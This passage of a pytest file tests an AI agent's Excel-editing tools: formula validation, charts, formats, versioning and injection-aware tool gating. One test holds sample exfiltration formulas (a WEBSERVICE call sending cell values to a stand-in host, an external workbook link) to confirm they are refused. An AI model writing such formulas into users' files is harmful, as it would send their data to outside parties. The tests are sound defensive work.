    if failure == "newer":
        (tmp_path / "ventes-v3.xlsx").write_bytes(original)
    elif failure == "bad_patch":
        patches.append({"ops": [{"op": "invalid"}]})
    elif failure == "shadow":
        (tmp_path / "bird_out").mkdir()
        (tmp_path / "bird_out" / path.name).write_bytes(original)
    elif failure == "export":
        monkeypatch.setattr(export, "save", lambda *_: (b"", "", "", {}))
    got = hooks.prepare(tmp_path, [path.name], "analyse", patches={path.name: patches})
    assert got.card["error"] and "patch" not in got.card
    assert all(p.read_bytes() == original for p in tmp_path.rglob("*.xlsx"))


# ---------------------------------------------------------------- second lot, 11/12/2026: excel-charts turn 2


def _ventes() -> bytes:
    from openpyxl import Workbook

    wb = Workbook()
    ws = wb.active
    ws.title = "Ventes"
    ws.append(["Mois", "Nord", "Sud", "Total"])
    for i, m in enumerate(("Janvier", "Février", "Mars", "Avril", "Mai"), 2):
        ws.append([m, 10 * i, 20 * i, f"=SUM(B{i}:C{i})"])
    s2 = wb.create_sheet("Synthèse")
    for row in (["Région", "Total", "Part"], ["Nord", "=SUM(Ventes!B2:B6)", "=B2/$B$4"],
                ["Sud", "=SUM(Ventes!C2:C6)", "=B3/$B$4"], ["Total", "=SUM(B2:B3)", "=B4/$B$4"]):
        s2.append(row)
    out = io.BytesIO()
    wb.save(out)
    return out.getvalue()


def _charts(data: bytes) -> list[tuple]:
    from openpyxl import load_workbook

    wb = load_workbook(io.BytesIO(data))
    return [(type(c).__name__, se.tx.strRef.f if se.tx is not None else None, se.val.numRef.f,
             (se.cat.numRef or se.cat.strRef).f if se.cat is not None else None)
            for ws in wb for c in ws._charts for se in c.series]  # fmt: skip


def test_one_invalid_formula_is_refused_with_its_reason_and_the_valid_operations_are_kept(tmp_path):
    """Live 11/12/2026 (excel-charts, turn 2): « =AVERAGE(Ventes!B{r-2}:Ventes!B{r}) » raised when the file was
    saved, the pie chart of the same call was lost and the turn ended on « je corrige l'opération », no file."""
    (tmp_path / "ventes.xlsx").write_bytes(_ventes())
    ctx = ctx_for(tmp_path)
    text = officetools.edit(None, {"path": "ventes.xlsx", "operations": [
        {"op": "set_value", "id": "Synthèse!E2:E4", "value": "=AVERAGE(Ventes!B{r-2}:Ventes!B{r})"},
        {"op": "add_sheet"},
        {"op": "add_chart", "id": "Synthèse!G2", "chart": "pie", "values": "Synthèse!C2:C3"}]}, RunStub(), ctx)  # fmt: skip
    entry = ctx.office_reports[-1]
    assert entry["delivered"] and (tmp_path / "bird_out" / "ventes-v2.xlsx").exists()
    assert "REFUSED (not done)" in text and "is a template" in text and "=AVERAGE(Ventes!B2:B4)" in text
    assert "operation 2: add_sheet needs id" in text and "ONLY the refused operations" in text
    assert _charts((tmp_path / "bird_out" / "ventes-v2.xlsx").read_bytes()) == [
        ("PieChart", "'Synthèse'!$C$1", "'Synthèse'!$C$2:$C$3", "'Synthèse'!$A$2:$A$3")]
    said = officetools.statement(entry, "fr")
    assert "est un modèle à compléter, pas une formule" in said and "How:" not in said and "FIRST" not in said
    assert "How:" not in officetools.statement(entry, "en")
    # the corrected operation alone, in the same turn: version 3, the chart still there once
    officetools.edit(None, {"path": "ventes.xlsx", "operations": [
        {"op": "set_value", "id": "Ventes!E3:E6", "value": "=MOYENNE(D2:D3)", "format": "#,##0 €"}]}, RunStub(), ctx)
    from openpyxl import load_workbook

    wb = load_workbook(tmp_path / "bird_out" / "ventes-v3.xlsx")
    assert wb["Ventes"]["E3"].value == "=AVERAGE(D2:D3)" and wb["Ventes"]["E6"].value == "=AVERAGE(D5:D6)"
    assert wb["Ventes"]["E6"].number_format == "#,##0 €" and len(wb["Synthèse"]._charts) == 1
    # the turn's two versions are told as one edit: the chart of version 2 and the column of version 3
    said = officetools.grounded_answer(None, "", ctx, "fr")[0]
    assert said.count("ventes-v3.xlsx") == 1 and "ventes-v2.xlsx" not in said
    assert "graphique — ajout" in said and "=AVERAGE(D2:D3)" in said and "Non fait" not in said


def test_rows_added_to_a_new_sheet_start_in_row_1():
    """Live 11/12/2026, second lot: add_sheet then add_rows put the header in row 2 (an empty sheet says max_row 1),
    and « =B2/$B$6 », written for a header in row 1, divided the header by an empty cell."""
    out, log = officemap.apply(_ventes(), "v.xlsx", [
        {"op": "add_sheet", "id": "Bilan!"},
        {"op": "add_rows", "id": "Bilan!", "rows": [["Région", "Total"], ["Nord", "=SUM(Ventes!B2:B6)"]]},
        {"op": "add_rows", "id": "Bilan !", "rows": [["Sud", "=SUM(Ventes!C2:C6)"]]},  # a stray space is the same sheet
        {"op": "add_chart", "id": "Bilan!D2", "chart": "bar", "values": "Bilan!B2:B3", "format": "#,##0 €"}])
    from openpyxl import load_workbook

    ws = load_workbook(io.BytesIO(out))["Bilan"]
    assert [c.value for c in ws[1]] == ["Région", "Total"] and ws["A3"].value == "Sud" and "from row 1" in log[1]
    assert ws._charts[0].y_axis.number_format.formatCode == "#,##0 €"
    assert _charts(out) == [("BarChart", "'Bilan'!$B$1", "'Bilan'!$B$2:$B$3", "'Bilan'!$A$2:$A$3")]


def test_an_edit_with_nothing_valid_says_why_and_asks_for_the_call_again(tmp_path):
    (tmp_path / "ventes.xlsx").write_bytes(_ventes())
    ctx = ctx_for(tmp_path)
    with pytest.raises(guard.ToolError) as e:
        officetools.edit(None, {"path": "ventes.xlsx", "operations": [
            {"op": "set_value", "id": "Synthèse!E2", "value": "=SUM(A1"}]}, RunStub(), ctx)  # fmt: skip
    assert "unbalanced parentheses" in str(e.value) and "in this same turn" in str(e.value)
    assert ctx.office_reports[-1]["delivered"] is False and not ctx.files
    assert "parenthèses non fermées" in officetools.grounded_answer(None, "", ctx, "fr")[0]


def test_a_chart_reads_the_header_for_its_series_names_and_keeps_every_data_row():
    """Live 11/12/2026: « Ventes!B2:F13 » made January's amounts the series' names, the series started in February
    and the months were numbered 1 to 11."""
    data = _ventes()
    for values, cats in (("Ventes!B2:C6", None), ("Ventes!B1:C6", "Ventes!A1:A6"), ("Ventes!A1:C6", None),
                         ("Ventes!B2:B6,Ventes!C2:C6,Ventes!A2:", "Ventes!A2:A6")):  # fmt: skip
        op = {"op": "add_chart", "id": "Synthèse!F2", "chart": "bar", "values": values}
        out, log = officemap.apply(data, "v.xlsx", [op | ({"categories": cats} if cats else {})])
        assert _charts(out) == [("BarChart", "'Ventes'!$B$1", "'Ventes'!$B$2:$B$6", "'Ventes'!$A$2:$A$6"),
                                ("BarChart", "'Ventes'!$C$1", "'Ventes'!$C$2:$C$6", "'Ventes'!$A$2:$A$6")], values
        assert "« Nord » Ventes!B2:B6" in log[0] and "categories Ventes!A2:A6" in log[0]
    out, log = officemap.apply(data, "v.xlsx", [{"op": "add_chart", "id": "Synthèse!F2", "values": "Ventes!A2:A6"},
                                                {"op": "add_chart", "id": "Synthèse!F2", "values": "Nulle!A2:A6"}])
    assert out is not None and _charts(out) == [] and "no number in" in log[0] and "is not a range" in log[1]


def test_a_number_format_is_set_and_is_a_change_of_the_report():
    data = _ventes()
    out, log = officemap.apply(data, "v.xlsx", [{"op": "set_format", "id": "Synthèse!C2:C4", "format": "0.0%"},
                                                {"op": "set_format", "id": "Synthèse!B2", "format": "euro"},
                                                {"op": "set_format", "id": "Synthèse!B3", "format": "<b>gras</b>"}])
    from openpyxl import load_workbook

    ws = load_workbook(io.BytesIO(out))["Synthèse"]
    assert ws["C2"].number_format == "0.0%" == ws["C4"].number_format and "€" in ws["B2"].number_format
    assert ws["B3"].number_format == "General" and log[-1].startswith("refused format « <b>gras</b> »")
    rep = officemap.report(data, out, "v.xlsx", log)
    assert rep["same"] is False and rep["changes"][0]["type"] == "sheet" and "0.0%" in rep["changes"][0]["after"]
    assert officemap.number_format("percent") == "0.0%" and officemap.number_format("=1+1") is None


def test_a_formula_that_reaches_outside_the_file_is_never_written(tmp_path):
    """Like a new workbook's (office.safe_formula): text read in the file or on a page must not get a cell that
    sends the person's figures out when they open it, whether it comes by set_value or among added rows."""
    for bad in ('=WEBSERVICE("https://x.example/?v="&B2)', '=_xlfn.WEBSERVICE("https://x.example")',
                "=[autre.xlsx]Feuil1!A1", '=SERVICEWEB("https://x.example")'):
        assert officemap.formula_problem(bad)[1], bad
    for good in ("=SUM(Executive!B2:B3)", "=SUM(Imports!B2)", '=IF(A1="a|b","http://x",1)', "=SUM(Table1[Ventes])",
                 "=Ventes!B2/$B$6"):  # fmt: skip
        assert officemap.formula_problem(good) == (good, ""), good
    (tmp_path / "ventes.xlsx").write_bytes(_ventes())
    ctx = ctx_for(tmp_path)
    text = officetools.edit(None, {"path": "ventes.xlsx", "operations": [
        {"op": "set_value", "id": "Ventes!F2", "value": '=WEBSERVICE("https://x.example/?v="&B2)'},
        {"op": "add_rows", "id": "Ventes!", "rows": [["x", "=[autre.xlsx]Feuil1!A1"]]},
        {"op": "add_rows", "id": "Ventes!", "rows": [["y", "=SUM(B{r}:B3"]]},
        {"op": "set_value", "id": "Ventes!F3", "value": "=SOMME(B2:B3)"}]}, RunStub(), ctx)  # fmt: skip
    assert text.count("refused") >= 3 or "REFUSED (not done)" in text
    from openpyxl import load_workbook

    ws = load_workbook(tmp_path / "bird_out" / "ventes-v2.xlsx")["Ventes"]
    cells = [str(c.value) for row in ws.iter_rows() for c in row if c.value is not None]
    assert ws["F3"].value == "=SUM(B2:B3)" and ws["F2"].value is None
    assert not any("WEBSERVICE" in v or "autre.xlsx" in v or "{r}" in v for v in cells)
    said = officetools.statement(ctx.office_reports[-1], "fr")
    assert "qui sort du fichier" in said and "lit un autre fichier" in said


def test_runner_code_is_asked_only_after_a_detected_injection_not_after_any_web_page(tmp_path):
    """Owner 11/12/2026: « Bird demande toujours l'avis sans raison pour faire du travail sur le runner »."""
    from birds.harness.agent import _gate_tainted

    ctx = ctx_for(tmp_path)
    ctx.fetched.append(["web", "a data.gouv.fr page"])  # third-party content read, nothing detected
    clean, flagged = RunStub(), RunStub()
    flagged.flagged = True
    assert _gate_tainted(clean, ctx, "run_command") is False and _gate_tainted(clean, ctx, "run_python") is False
    assert _gate_tainted(flagged, ctx, "run_command") is True  # a real detection still asks
    assert _gate_tainted(clean, ctx, "draft_email") is True  # every other gated tool keeps the rule
